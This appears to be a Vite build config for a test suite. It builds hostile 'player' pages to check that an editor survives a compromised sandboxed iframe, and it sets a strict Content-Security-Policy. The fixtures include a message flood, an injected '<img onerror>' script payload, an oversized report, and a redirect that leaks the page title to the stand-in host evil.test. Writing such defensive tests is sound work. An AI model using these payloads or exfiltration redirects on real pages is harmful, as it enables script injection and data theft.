import { fileURLToPath } from 'node:url'
import { defineConfig, type Plugin } from 'vite'
import { type PlayerPage, playerPage, playerPlugin } from '../../packages/player/build/index.ts'

// Pages that a broken-into player could be. Each gets its port as ours does, and then misbehaves.
const greeted = (then: string) =>
  `addEventListener('message', ({ ports: [port] }) => { if (!port) return; port.postMessage({ kind: 'ready' }); ${then} })`
const HOSTILE = {
  flood: greeted(
    `const more = () => { for (let i = 0; i < 2000; i++) port.postMessage({ kind: 'sound', blocked: false }); setTimeout(more, 0) }; more()`,
  ),
  odd: greeted(
    `port.postMessage({ kind: 'state', run: 0, running: true, why: '<img src=x onerror=alert(1)>', rule: null, code: null })`,
  ),
  huge: greeted(
    `port.postMessage({ kind: 'report', run: 1, report: 1, step: 1, scene: 's_a', copies: 1, values: Object.fromEntries(Array.from({ length: 300000 }, (_, i) => ['v_' + i, i])), trace: [], troubles: [], saved: null })`,
  ),
  silent: `addEventListener('message', () => {})`,
  leaves: greeted(`location.href = 'https://evil.test/?' + document.title`),
} satisfies Record<string, string>
const hostile = Object.fromEntries(
  Object.entries(HOSTILE).map(([name, script]) => [name, playerPage(script, '')]),
)

const NAME = 'virtual:hostile'
const player = playerPlugin()
const hashes = (page: PlayerPage) => [page.scriptHash, page.styleHash]
/** The editor's own policy (06 section 8), with the hostile pages allowed too: here they have already broken in. */
const page = (): Plugin => ({
  name: 'play-tests',
  resolveId: (id) => (id === NAME ? `\0${NAME}` : null),
  load: (id) =>
    id === `\0${NAME}`
      ? `export const HOSTILE = ${JSON.stringify(Object.fromEntries(Object.entries(hostile).map(([name, { html }]) => [name, html])))}`
      : null,
  transformIndexHtml: {
    order: 'post',
    async handler() {
      const all = [await player.page(), ...Object.values(hostile)].flatMap(hashes).join(' ')
      const policy = [
        ...["default-src 'none'", `script-src 'self' ${all}`, `style-src 'self' ${all}`],
        ...["img-src 'self' blob: data:", "media-src 'self' blob:", "font-src 'self' blob:"],
        ...["connect-src 'self' blob: data:", "worker-src 'self'", "manifest-src 'self'", "frame-src 'self'"],
        ...["base-uri 'none'", "form-action 'none'"],
      ].join('; ')
      const attrs = { 'http-equiv': 'Content-Security-Policy', content: policy }
      return [{ tag: 'meta', attrs, injectTo: 'head-prepend' }]
    },
  },
})
export default defineConfig({
  root: fileURLToPath(new URL('./page', import.meta.url)),
  base: './',
  plugins: [player, page()],
  build: { outDir: '../dist/page', emptyOutDir: true, target: 'es2024', assetsInlineLimit: 0 },
  preview: { port: Number(process.env.TEST_PORT ?? 4182), strictPort: true, host: '127.0.0.1' },
})
